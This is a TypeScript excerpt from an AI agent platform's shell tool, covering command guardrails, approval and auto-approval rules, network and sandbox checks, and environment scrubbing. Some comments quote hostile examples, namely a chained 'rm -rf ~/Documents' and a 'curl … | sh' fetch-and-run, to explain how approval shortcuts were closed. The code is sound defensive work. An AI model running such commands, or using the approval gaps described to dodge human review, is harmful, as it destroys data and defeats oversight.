    if (this.workspace.permissions.shell !== true) {
      throw new Error(
        'Tool "run_command" is unavailable because the active access profile does not expose command tools',
      );
    }

    // Check if command is blocked by guardrails BEFORE anything else
    const blockCheck = GuardrailManager.isCommandBlocked(command);
    if (blockCheck.blocked) {
      throw new Error(
        `Command blocked by guardrails: "${command}"\n` +
          `Matched pattern: ${blockCheck.pattern}\n` +
          `This command has been blocked for safety. You can modify blocked patterns in Settings > Guardrails.`,
      );
    }

    const applyPatchViaShell = isDirectApplyPatchInvocation(String(command || ""));
    if (applyPatchViaShell) {
      // Models trained on Codex reach for its `apply_patch` shell helper; CoWork has no
      // such tool, so point them at the file tools that do exist.
      const remediation =
        "Tool protocol violation: run_command cannot invoke apply_patch, and CoWork OS has no apply_patch tool. " +
        "Use edit_file to change an existing file or write_file to create or replace one.";
      this.daemon.logEvent(this.taskId, "tool_protocol_violation", {
        tool: "run_command",
        command,
        reason: "apply_patch_via_shell",
        remediation: "use_edit_file_or_write_file",
        message: remediation,
      });
      throw new Error(remediation);
    }

    const networkCommand = isLikelyNetworkShellCommand(command);
    const policies = loadPolicies();
    const policyFingerprint = (policy: AdminPolicies) =>
      authorizationFingerprint({
        version: policy.version,
        updatedAt: policy.updatedAt,
        runtime: policy.runtime,
      });
    const runtimePolicy = policyFingerprint(policies);
    const policyVersion = process.env.COWORK_ACCESS_POLICY_VERSION || "boundary";
    const beforeEffect = async () => {
      const checkScope = () => {
        assertExternalActionCurrent();
        if (options?.signal?.aborted) throw new Error("Command execution cancelled before effect");
        const effective =
          typeof this.daemon.getEffectiveWorkspaceForTask === "function"
            ? this.daemon.getEffectiveWorkspaceForTask(this.taskId)
            : this.workspace;
        if (
          !effective ||
          this.getShellAccessScopeFingerprint(effective) !== approvedScope ||
          this.getShellAccessScopeFingerprint(this.workspace) !== approvedScope ||
          policyFingerprint(loadPolicies()) !== runtimePolicy ||
          (process.env.COWORK_ACCESS_POLICY_VERSION || "boundary") !== policyVersion
        )
          throw new Error(
            "Shell authority changed after command admission; request approval again.",
          );
      };
      checkScope();
      if (typeof this.daemon.getDatabase === "function") {
        await enforceResponsibilityToolPolicy(
          this.daemon.getDatabase(),
          this.taskId,
          this.workspace.id,
          this.workspace.path,
          "run_command",
          { command, cwd, ...(background ? { background: true } : {}) },
        );
      } else if (typeof this.daemon.getTaskById === "function") {
        const task = await this.daemon.getTaskById(this.taskId);
        if (task?.agentConfig?.responsibilityRun || task?.agentConfig?.automationRoutineId)
          throw new Error("Responsibility policy storage is unavailable");
      }
      checkScope();
    };
    const cwd = resolveCommandCwd(this.workspace.path, options?.cwd);
    const cwdAccess = evaluateWorkspaceFilesystemAccess(this.workspace, cwd, "read");
    if (cwdAccess.decision !== "allow") {
      throw new Error(
        `Shell working directory is outside the active access profile boundary: ${cwd}`,
      );
    }
    if (networkCommand) {
      if (
        this.workspace.permissions.network !== true ||
        this.workspace.permissions.accessNetworkMode === "disabled"
      ) {
        throw new Error(
          "This shell command is blocked because the active profile disables network access.",
        );
      }
      if (!this.shouldAllowShellNetwork(policies, true)) {
        throw new Error(
          "This shell command is blocked because shell network access is not allowed by the active policy. Use web_fetch, http_request, or web_search instead of retrying shell networking.",
        );
      }
    }
    // Shell text cannot prove that arbitrary scripts, dynamic imports, or child
    // processes stay offline. Even the macOS no-network sandbox permits local
    // connections that a proxy can relay. Require invocation-specific consent
    // for every shell command under an on-request network profile.
    const networkRequiresApproval = this.workspace.permissions.accessNetworkMode === "on-request";

    // Check if command is trusted (auto-approve without user confirmation)
    const trustCheck = GuardrailManager.isCommandTrusted(command);
    const autoApproveEnabled = BuiltinToolsSettingsManager.getToolAutoApprove("run_command");
    const approvalMode: RunCommandApprovalMode =
      BuiltinToolsSettingsManager.getRunCommandApprovalMode();
    const safeForAutoApproval = this.isAutoApprovalSafe(command);
    // Taking another identity, overwriting a device or stopping the machine always needs
    // consent, whatever else says the command is safe. This is the outer bar: it must sit
    // outside the widening below, or the older `safeForAutoApproval` check would clear a name
    // it happens not to list, such as `doas`.
    const barredFromAutoApproval = runsAutoApprovalBarredCommand(maskShellDataArguments(command));
    // `cowork tools auto-approve run_command on` is the person's own decision to let `rm` run
    // unattended, and says so. The desktop switch "Auto-approve safe commands" promises only
    // non-destructive commands, so it leaves `rm` asking. This widens only this one lane: the
    // permission engine still refuses discarding Git work, force-pushing and publishing. Under
    // Full access the command runs without a sandbox, so nothing here limits which paths `rm`
    // reaches beyond the guardrails. Trusted *prefix* patterns keep the stricter check, because
    // a bare prefix match on "git" would otherwise carry `git status; rm -rf ~/Documents`.
    const safeForSettingAutoApproval =
      autoApproveEnabled &&
      !barredFromAutoApproval &&
      (safeForAutoApproval || BuiltinToolsSettingsManager.getRmAutoApprove());
    const bundleEligible =
      !networkRequiresApproval && approvalMode === "single_bundle" && safeForAutoApproval;
    let approved = false;
    const signature = this.getCommandSignature(command);
    const now = Date.now();

    const typedAuthorizationAvailable =
      typeof (this.daemon as Any)?.authorizeToolAction === "function";
    const backgroundNotice = background
      ? " It keeps running in the background until it is stopped or the task is cancelled."
      : "";
    // Only the approval below that a person must answer, every time, can also carry this consent.
    const asksUnsandboxed =
      networkRequiresApproval && (await this.willAskToRunUnsandboxed(command, policies));
    const unsandboxedDetails = asksUnsandboxed
      ? { unsandboxed: true, reason: "no_os_sandbox_available" }
      : {};
    const networkDescription = networkRequiresApproval
      ? "Approve this shell command and its potential network access for this invocation. Shell scripts can access the network even when the command text does not show it."
      : "Review the shell command below before approving.";
    const approvalDescription = asksUnsandboxed
      ? `${networkDescription} ${UNSANDBOXED_APPROVAL_TEXT}`
      : networkDescription;

    if (typedAuthorizationAvailable) {
      // The daemon is the single execution authority.  In-scope commands are
      // authorized silently; only a real policy exception reaches its
      // reviewer.  Local command-pattern heuristics below remain only for
      // legacy test doubles/embedders that predate the typed broker.
      approved = await authorizeToolActionWithFallback(this.daemon, this.taskId, {
        toolName: "run_command",
        approvalType: "run_command",
        description: approvalDescription + backgroundNotice,
        details: {
          command,
          cwd,
          ...(background ? { background: true } : { timeout: options?.timeout || DEFAULT_TIMEOUT }),
          approvalMode,
          bundleScope: bundleEligible ? "safe_commands_in_this_task" : undefined,
          network: networkCommand || networkRequiresApproval,
          ...unsandboxedDetails,
          // The card shows exactly what will run, so the user can review it before approving.
          approvalPreview: { label: "Command", text: command },
        },
        // The daemon's auto-approve path matches trusted rules by bare command
        // prefix, so `git status; rm -rf ~/Documents` matches `git` and is
        // allowed without ever reaching a reviewer. These two facts are the
        // same guards the legacy branches below apply; they must gate the
        // typed path too, or they are dead code in every shipping build.
        allowAutoApprove:
          (safeForAutoApproval || safeForSettingAutoApproval) &&
          !barredFromAutoApproval &&
          !networkRequiresApproval,
        ...(networkRequiresApproval
          ? { requireExplicitApproval: true, noStandingApproval: true }
          : {}),
        signal: options?.signal,
      });
    } else if (!networkRequiresApproval && bundleEligible && this.isBundleApprovalActive(now)) {
      approved = true;
      this.recordBundleApproval(now);
      this.daemon.logEvent(this.taskId, "log", {
        message: `Auto-approved command via single bundle (${this.bundleApproval?.count || 1} approved in current bundle)`,
        command,
      });
    } else if (!networkRequiresApproval && autoApproveEnabled && safeForSettingAutoApproval) {
      approved = true;
      this.daemon.logEvent(this.taskId, "log", {
        message: "Auto-approved command (user setting enabled)",
        command,
      });
    } else if (!networkRequiresApproval && trustCheck.trusted && safeForAutoApproval) {
      // Auto-approve trusted commands. `safeForAutoApproval` is required here
      // for the same reason as the branch above: without it, a command bearing
      // rm/sudo auto-approved as long as some trusted prefix matched it.
      approved = true;
      this.daemon.logEvent(this.taskId, "log", {
        message: `Auto-approved trusted command (matched: ${trustCheck.pattern})`,
        command,
      });
    } else {
      const previousApproval = signature ? this.recentApprovals.get(signature) : undefined;

      if (
        !networkRequiresApproval &&
        signature &&
        previousApproval &&
        now - previousApproval.approvedAt <= this.approvalWindowMs &&
        safeForAutoApproval
      ) {
        approved = true;
        previousApproval.count += 1;
        previousApproval.approvedAt = now;
        this.recentApprovals.set(signature, previousApproval);
        this.daemon.logEvent(this.taskId, "log", {
          message: `Auto-approved similar command (approved ${previousApproval.count}x in last ${Math.round(this.approvalWindowMs / 1000)}s)`,
          command,
        });
      } else {
        // Request user approval before executing
        approved = await this.daemon.requestApproval(
          this.taskId,
          "run_command",
          (bundleEligible
            ? "Single approval bundle for this task: subsequent safe commands may run without another prompt until you deny or the task ends."
            : approvalDescription) + backgroundNotice,
          {
            command,
            cwd,
            ...(background
              ? { background: true }
              : { timeout: options?.timeout || DEFAULT_TIMEOUT }),
            approvalMode,
            bundleScope: bundleEligible ? "safe_commands_in_this_task" : undefined,
            network: networkCommand || networkRequiresApproval,
            ...unsandboxedDetails,
            approvalPreview: { label: "Command", text: command },
          },
          {
            signal: options?.signal,
            ...(networkRequiresApproval
              ? {
                  allowAutoApprove: false,
                  requireExplicitApproval: true,
                  noStandingApproval: true,
                }
              : {}),
          },
        );

        assertExternalActionCurrent();
        if (approved && signature) {
          this.recentApprovals.set(signature, { approvedAt: now, count: 1 });
        }
        if (approved && bundleEligible) {
          this.recordBundleApproval(now);
          this.daemon.logEvent(this.taskId, "log", {
            message: "Single approval bundle activated for safe shell commands in this task",
            command,
          });
        }
      }
    }

    if (!approved) {
      const denial =
        typeof this.daemon.consumeApprovalDenialReason === "function"
          ? this.daemon.consumeApprovalDenialReason(this.taskId, "run_command")
          : null;
      throw new Error(
        "Command execution was not approved. The request may have been denied by policy, unavailable in this task configuration, expired, or declined by the user" +
          (denial ? `: ${denial.summary}` : "; inspect the authorization event for the reason.") +
          (denial?.approvalUnavailable
            ? " Nobody can be asked for approval in this run, so take a route that needs none."
            : ""),
      );
    }
    if (options?.signal?.aborted) {
      throw new Error("Command execution cancelled after approval expired");
    }

    await beforeEffect();
    if (options?.authorizeDispatch) {
      await options.authorizeDispatch();
      await beforeEffect();
    }

    // Log the command execution attempt
    this.daemon.logEvent(this.taskId, "tool_call", {
      tool: "run_command",
      command,
      cwd: options?.cwd || this.workspace.path,
      ...(background ? { background: true } : {}),
    });
    // This grant is local to this admitted invocation, never stored on the tool instance.
    return {
      cwd,
      policies,
      beforeEffect,
      networkApproved: networkRequiresApproval,
      unsandboxedApproved: asksUnsandboxed,
    };
  }

  private async runAuthorizedCommand(
    command: string,
    cwd: string,
    policies: AdminPolicies,
    beforeEffect: () => Promise<void>,
    networkApproved: boolean,
    unsandboxedApproved: boolean,
    options?: {
      timeout?: number;
      env?: Record<string, string>;
      signal?: AbortSignal;
      verifyShellContext?: () => Promise<void>;
    },
  ): Promise<RunCommandResult> {
    // A check attesting to a specific checkout must execute itself. A concurrent build
    // with an identical command and working directory may have read an older revision.
    const verificationCommandKey = options?.verifyShellContext
      ? null
      : this.getVerificationCommandKey(command, cwd);
    let ownedVerification: { startedAt: number } | undefined;
    if (verificationCommandKey) {
      const reused = await this.waitForVerificationCommandResult(verificationCommandKey);
      if (reused) return reused;
      this.markVerificationCommandRunning(verificationCommandKey);
      ownedVerification = ShellTools.runningVerificationCommands.get(verificationCommandKey);
    }
    const validateEffect = beforeEffect;
    beforeEffect = async () => {
      try {
        await options?.verifyShellContext?.();
        await validateEffect();
      } catch (error) {
        if (
          verificationCommandKey &&
          ownedVerification &&
          ShellTools.runningVerificationCommands.get(verificationCommandKey) === ownedVerification
        )
          ShellTools.runningVerificationCommands.delete(verificationCommandKey);
        throw error;
      }
    };
    const dirName = (() => {
      const parts = cwd.replace(/\\/g, "/").split("/").filter(Boolean);
      return parts[parts.length - 1] ?? "";
    })();
    const promptPrefix = dirName ? `$ ${dirName} % ` : `$ `;
    const timeout = Math.min(options?.timeout || DEFAULT_TIMEOUT, MAX_TIMEOUT);
    const persistentShellAllowed = shouldUsePersistentShell(command);
    if (this.needsCommandSandbox(command, policies, networkApproved)) {
      const sandboxResult = await this.runCommandInSandbox(command, {
        cwd,
        timeout,
        promptPrefix,
        env: options?.env,
        policies,
        signal: options?.signal,
        beforeEffect,
        networkApproved,
        unsandboxedApproved,
      });
      if (sandboxResult) {
        return this.recordVerificationCommandResult(verificationCommandKey, sandboxResult);
      }
    }

    if (persistentShellAllowed) {
      this.daemon.logEvent(this.taskId, "command_output", {
        command,
        cwd,
        type: "start",
        output: `${promptPrefix}${command}\n`,
      });
      try {
        const persistentResult = await ShellSessionManager.getInstance().runCommand({
          taskId: this.taskId,
          workspaceId: this.workspace.id,
          workspacePath: this.workspace.path,
          command,
          cwd,
          beforeExecute: beforeEffect,
          signal: options?.signal,
          timeoutMs: Math.min(options?.timeout || DEFAULT_TIMEOUT, MAX_TIMEOUT),
          fallbackRunner: async () => ({
            success: false,
            stdout: "",
            stderr: "Persistent shell fallback requested.",
            exitCode: null,
            terminationReason: "error",
            truncated: false,
          }),
        });
        // The session manager reports every stop as user_stopped. When this call
        // was aborted (at its own or the step's deadline) the user did not stop it.
        const terminationReason: CommandTerminationReason | undefined =
          persistentResult.terminationReason === "user_stopped" && options?.signal?.aborted
            ? "timeout"
            : persistentResult.terminationReason;
        if (persistentResult.sessionEvent) {
          this.daemon.logEvent(
            this.taskId,
            `shell_session_${persistentResult.sessionEvent.action}`,
            persistentResult.sessionEvent,
          );
        }
        if (persistentResult.stdout) {
          this.daemon.logEvent(this.taskId, "command_output", {
            command,
            cwd,
            type: "stdout",
            output: this.sanitizeCommandOutput(persistentResult.stdout),
          });
        }
        if (persistentResult.stderr) {
          this.daemon.logEvent(this.taskId, "command_output", {
            command,
            cwd,
            type: "stderr",
            output: this.sanitizeCommandOutput(persistentResult.stderr),
          });
        }
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          cwd,
          type: "end",
          exitCode: persistentResult.exitCode,
          success: persistentResult.success,
          terminationReason,
        });
        if (persistentResult.usedPersistentSession) {
          // Redact before cutting so a secret is never split across the omission.
          const stdout = boundOutput(
            this.sanitizeCommandOutput(persistentResult.stdout),
            MAX_OUTPUT_SIZE,
          );
          const stderr = boundOutput(
            this.sanitizeCommandOutput(persistentResult.stderr),
            MAX_OUTPUT_SIZE,
          );
          return this.recordVerificationCommandResult(verificationCommandKey, {
            success: persistentResult.success,
            stdout: stdout.text,
            stderr: stderr.text,
            exitCode: persistentResult.exitCode,
            truncated: persistentResult.truncated || stdout.truncated || stderr.truncated,
            terminationReason,
            ...(persistentResult.terminationReason === "timeout"
              ? { timedOutAfterMs: timeout }
              : {}),
          });
        }
      } catch (error) {
        const errorMessage = error instanceof Error ? error.message : String(error);
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          cwd,
          type: "error",
          output: `\n[Error: ${errorMessage}]\n`,
          terminationReason: "error",
        });
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          cwd,
          type: "end",
          exitCode: null,
          success: false,
          terminationReason: "error",
        });
        // Log a fallback event using real session info if available, otherwise skip.
        const realSession = ShellSessionManager.getInstance().getSessionInfo(
          this.taskId,
          this.workspace.id,
        );
        if (realSession) {
          this.daemon.logEvent(this.taskId, "shell_session_updated", {
            action: "updated",
            taskId: this.taskId,
            workspaceId: this.workspace.id,
            session: {
              ...realSession,
              status: "fallback" as const,
              lastError: error instanceof Error ? error.message : String(error),
              updatedAt: Date.now(),
            },
            reason: "persistent_shell_fallback",
            timestamp: Date.now(),
          });
        }
      }
    }

    await beforeEffect();
    const { resolvedShell, safeEnv, effectiveCommand, isCliAgentCommand } = this.prepareDirectSpawn(
      command,
      options?.env,
    );

    // Emit the command being executed (show original command, not wrapped)
    this.daemon.logEvent(this.taskId, "command_output", {
      command,
      cwd,
      type: "start",
      output: `${promptPrefix}${command}\n`,
    });

    return new Promise((resolve) => {
      let stdout = "";
      let stderr = "";
      let killed = false;
      let aborted = false;

      // Increment session ID to invalidate any pending escalation timeouts from previous commands
      this.processSessionId++;
      // Clear any leftover escalation timeouts from previous commands
      this.clearEscalationTimeouts();

      // Use a shell to handle complex commands with pipes, redirects, etc.
      // Own the POSIX group so cancellation still reaches children when pgrep
      // times out or a shell exits before its output-holding descendants.
      const ownsProcessGroup = process.platform !== "win32";
      const child = dispatchExternal(() =>
        spawn(resolvedShell, getShellArgs(resolvedShell, effectiveCommand), {
          cwd,
          env: safeEnv,
          detached: ownsProcessGroup,
          stdio: ["pipe", "pipe", "pipe"], // Enable stdin for interactive commands
        }),
      );

      // Store reference to active process for stdin support
      this.activeProcess = child;
      this.activeProcessGroupPid = ownsProcessGroup ? (child.pid ?? null) : null;

      // Set timeout. Kill the whole process tree at once: signalling only the shell
      // leaves its children running and holding the output pipes (and this call)
      // open, and background jobs ignore SIGINT.
      const timeoutId = setTimeout(() => {
        killed = true;
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          type: "error",
          output: `\n[Command timed out after ${timeout / 1000}s]\n`,
        });
        this.killProcess(true, "system");
      }, timeout);

      // The executor aborts the call at its own deadline or on cancellation; stop
      // the command then too instead of leaving it running unobserved.
      const onAbort = () => {
        if (killed || aborted) return;
        aborted = true;
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          type: "error",
          output: "\n[Command stopped because the tool call was aborted]\n",
        });
        this.killProcess(true, "system");
      };
      options?.signal?.addEventListener("abort", onAbort, { once: true });
      if (options?.signal?.aborted) onAbort();

      // Stream stdout
      child.stdout.on("data", (data: Buffer) => {
        const raw = isCliAgentCommand
          ? stripScriptControlCodes(data.toString("utf-8"))
          : data.toString("utf-8");
        const chunk = this.sanitizeCommandOutput(raw);
        stdout += chunk;
        // Emit live output
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          type: "stdout",
          output: chunk,
        });
      });

      // Stream stderr
      child.stderr.on("data", (data: Buffer) => {
        const raw = isCliAgentCommand
          ? stripScriptControlCodes(data.toString("utf-8"))
          : data.toString("utf-8");
        const chunk = this.sanitizeCommandOutput(raw);
        stderr += chunk;
        // Emit live output
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          type: "stderr",
          output: chunk,
        });
      });

      child.on("close", (code: number | null) => {
        clearTimeout(timeoutId);
        options?.signal?.removeEventListener("abort", onAbort);
        this.activeProcess = null; // Clear active process reference
        this.activeProcessGroupPid = null;
        // Clear any pending escalation timeouts to prevent killing reused PIDs
        this.clearEscalationTimeouts();

        // Determine termination reason to signal the agent
        let terminationReason: CommandTerminationReason = "normal";
        if (this.userKillRequested) {
          terminationReason = "user_stopped";
        } else if (killed || aborted) {
          terminationReason = "timeout";
        }

        // Reset for next command
        this.userKillRequested = false;

        const success = terminationReason === "normal" && code === 0;
        const truncatedStdout = this.truncateOutput(stdout);
        const truncatedStderr = this.truncateOutput(stderr);
        const exitCodeLabel = code === null ? "unknown" : String(code);
        const errorMessage =
          terminationReason === "timeout"
            ? killed
              ? `Command timed out after ${timeout / 1000}s`
              : "Command stopped because the tool call was aborted"
            : terminationReason === "user_stopped"
              ? "Command stopped by user"
              : !success
                ? `Command exited with code ${exitCodeLabel}`
                : undefined;

        // Emit command completion with termination reason
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          type: "end",
          exitCode: code,
          success,
          terminationReason,
        });

        this.daemon.logEvent(this.taskId, "tool_result", {
          tool: "run_command",
          success,
          exitCode: code,
          terminationReason,
          error: errorMessage,
        });

        resolve(
          this.recordVerificationCommandResult(verificationCommandKey, {
            success,
            stdout: this.sanitizeCommandOutput(truncatedStdout),
            stderr: this.sanitizeCommandOutput(truncatedStderr),
            exitCode: code,
            truncated: stdout.length > MAX_OUTPUT_SIZE || stderr.length > MAX_OUTPUT_SIZE,
            terminationReason,
            ...(terminationReason === "timeout" && killed ? { timedOutAfterMs: timeout } : {}),
          }),
        );
      });

      child.on("error", (error: Error) => {
        clearTimeout(timeoutId);
        options?.signal?.removeEventListener("abort", onAbort);
        this.activeProcess = null; // Clear active process reference
        this.activeProcessGroupPid = null;
        // Clear any pending escalation timeouts to prevent killing reused PIDs
        this.clearEscalationTimeouts();
        // Reset user kill flag
        this.userKillRequested = false;

        const terminationReason: CommandTerminationReason = "error";

        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          type: "error",
          output: `\n[Error: ${error.message}]\n`,
          terminationReason,
        });

        this.daemon.logEvent(this.taskId, "tool_result", {
          tool: "run_command",
          success: false,
          error: error.message,
          terminationReason,
        });

        resolve(
          this.recordVerificationCommandResult(verificationCommandKey, {
            success: false,
            stdout: this.sanitizeCommandOutput(this.truncateOutput(stdout)),
            stderr: this.sanitizeCommandOutput(error.message),
            exitCode: null,
            terminationReason,
          }),
        );
      });
    });
  }

  /**
   * Shell, minimal environment and effective command line for a command that
   * runs without an OS sandbox.
   */
  private prepareDirectSpawn(
    command: string,
    env: Record<string, string> | undefined,
  ): {
    resolvedShell: string;
    safeEnv: Record<string, string>;
    effectiveCommand: string;
    isCliAgentCommand: boolean;
  } {
    // Create a minimal, safe environment (don't leak sensitive process.env vars like API keys)
    const resolvedShell = resolveShellForCommandExecution();

    // Detect if this command invokes a CLI agent (codex / claude) that needs
    // special environment (API keys) and PTY allocation.
    // Match only when the agent command appears as the first command token or after a
    // shell separator (;, |, &) to avoid false-positives on paths like
    // /usr/local/codex-backup or variables that contain the word.
    const isCliAgentCommand = /(?:^|[;&|])\s*(?:codex|claude)\b/.test(command);

    const safeEnv: Record<string, string> =
      process.platform === "win32"
        ? {
            PATH: buildSafeShellPath(process.platform, process.env.PATH),
            USERPROFILE: process.env.USERPROFILE || "",
            USERNAME: process.env.USERNAME || "",
            HOMEDRIVE: process.env.HOMEDRIVE || "C:",
            HOMEPATH: process.env.HOMEPATH || "\\Users\\" + (process.env.USERNAME || ""),
            TEMP: process.env.TEMP || process.env.TMP || "C:\\Windows\\Temp",
            TMP: process.env.TMP || process.env.TEMP || "C:\\Windows\\Temp",
            SystemRoot: process.env.SystemRoot || "C:\\Windows",
            COMSPEC: process.env.COMSPEC || "C:\\Windows\\System32\\cmd.exe",
            ...env,
          }
        : {
            // Essential system variables only (Unix/macOS)
            PATH: buildSafeShellPath(process.platform, process.env.PATH),
            HOME: process.env.HOME || "",
            USER: process.env.USER || "",
            SHELL: resolvedShell,
            LANG: process.env.LANG || "en_US.UTF-8",
            TERM: process.env.TERM || "xterm-256color",
            TMPDIR: process.env.TMPDIR || "/tmp",
            // `bash -c` reads ~/.bashrc when its stdin is a socket, as Node's pipes are, and it
            // is the outermost shell: it takes that for a remote login. Keys exported there
            // would reach the command, and a tool only on that PATH would look installed.
            SHLVL: "1",
            ...env,
          };
    // Nobody is at a terminal to answer prompts; explicit options.env values win.
    applyNonInteractiveEnvDefaults(safeEnv);

    // Forward auth keys and runtime config for CLI agent commands.
    if (isCliAgentCommand && process.platform !== "win32") {
      const CLI_AGENT_ENV_PASSTHROUGH = [
        // Auth credentials
        "ANTHROPIC_API_KEY",
        "OPENAI_API_KEY",
        "CODEX_API_KEY",
        "AWS_REGION",
        "AWS_ACCESS_KEY_ID",
        "AWS_SECRET_ACCESS_KEY",
        "AWS_SESSION_TOKEN",
        "CLOUD_ML_REGION",
        "GOOGLE_APPLICATION_CREDENTIALS",
        // Runtime config (not secret keys, but required for correct operation)
        "ANTHROPIC_MODEL", // selects which Anthropic model the CLI agent uses
        "XDG_CONFIG_HOME",
        "NPM_CONFIG_PREFIX",
        "NVM_DIR",
        "NODE_PATH",
      ];
      for (const key of CLI_AGENT_ENV_PASSTHROUGH) {
        // CoWork never hands a Claude subscription token on as an API key.
        if (key === "ANTHROPIC_API_KEY" && isAnthropicSubscriptionToken(process.env[key])) continue;
        if (process.env[key] && !safeEnv[key]) {
          safeEnv[key] = process.env[key]!;
        }
      }
    }

    // Wrap CLI agent commands with `script` to allocate a PTY (prevents hang bug)
    let effectiveCommand = command;
    if (isCliAgentCommand && process.platform !== "win32") {
      if (process.platform === "darwin") {
        // macOS: script -q /dev/null <command>
        effectiveCommand = `script -q /dev/null ${command}`;
      } else {
        // Linux: script -qc "<command>" /dev/null
        effectiveCommand = `script -qc ${JSON.stringify(command)} /dev/null`;
      }
    }
    Object.assign(safeEnv, auditShellEnvironment());
    return { resolvedShell, safeEnv, effectiveCommand, isCliAgentCommand };
  }

  /**
   * Key for the recent-approval reuse window.
   *
   * Two commands that share a signature share an approval, so this is a
   * security key as well as a convenience: normalizing arguments is what lets
   * one approval cover a batch (`sips … A.png`, `sips … B.png`) instead of
   * prompting per file.
   *
   * That normalization is unsafe exactly when the argument *is* the program —
   * `sh -c "npm test"` and `sh -c "curl http://host/a | sh"` collapse to the
   * same `sh -c "<arg>"`, so approving a test run also auto-approved arbitrary
   * code for the rest of the window. Commands that chain/pipe, or whose
   * executable is an interpreter, are therefore keyed verbatim and only ever
   * match a byte-identical repeat.
   */
  private getCommandSignature(command: string): string {
    if (!command) return "";
    const collapsed = command.trim().replace(/\s+/g, " ");

    if (containsShellControlOperator(collapsed) || this.invokesInterpreter(collapsed)) {
      return collapsed;
    }

    let signature = collapsed;
    signature = signature.replace(/"(?:[^"\\]|\\.)*"/g, '"<arg>"');
    signature = signature.replace(/'(?:[^'\\]|\\.)*'/g, "'<arg>'");
    signature = signature.replace(/(?:\/Users\/[^\s]+|~\/[^\s]+|\/[^\s]+)/g, "<path>");
    signature = signature.replace(/\b\d+(?:\.\d+)?\b/g, "<num>");
    signature = signature.replace(/\b[A-Za-z0-9_-]{20,}\b/g, "<id>");
    return signature;
  }

  /**
   * True when the first word of `command` is a shell or language interpreter,
   * i.e. when its arguments carry code rather than data.
   */
  private invokesInterpreter(command: string): boolean {
    const first = command.split(" ")[0] || "";
    const executable = first.replace(/^.*[\\/]/, "").toLowerCase();
    return INTERPRETER_EXECUTABLES.has(executable);
  }

  /**
   * Safety check for auto-approving similar commands
   */
  private isAutoApprovalSafe(command: string): boolean {
    return !runsSensitiveShellCommand(maskShellDataArguments(command));
  }

  /**
   * Whether an approval bundle is still active for this task.
   */
  private isBundleApprovalActive(now: number): boolean {
    return Boolean(
      this.bundleApproval && now - this.bundleApproval.approvedAt <= this.bundleApprovalWindowMs,
    );
  }

  /**
   * Refresh bundle approval bookkeeping.
   */
  private recordBundleApproval(now: number): void {
    if (
      this.bundleApproval &&
      now - this.bundleApproval.approvedAt <= this.bundleApprovalWindowMs
    ) {
      this.bundleApproval.approvedAt = now;
      this.bundleApproval.count += 1;
      return;
    }
    this.bundleApproval = { approvedAt: now, count: 1 };
  }

  /**
   * Truncate output to prevent context overflow. Keeps the start and the end:
   * errors, failing tests and summaries are printed last.
   */
  private truncateOutput(output: string): string {
    return boundOutput(output, MAX_OUTPUT_SIZE).text;
  }

  /**
   * Redact sensitive output before it reaches task logs or model context.
   */
  private sanitizeCommandOutput(output: string): string {
    return redactShellOutput(output);
  }
}

// Export validation functions for testing
export const _testUtils = {
  isValidPid,
  isValidUsername,
  isProcessOwnedByCurrentUser,
  getDescendantPids,
  killProcessTree,
  resolveCommandCwd,
  shouldUsePersistentShell,
  shouldSandboxShellCommand,
  isSandboxRuntimeFailure,
  buildEmptyCommandFailureMessage,
  buildSafeShellPath,
};
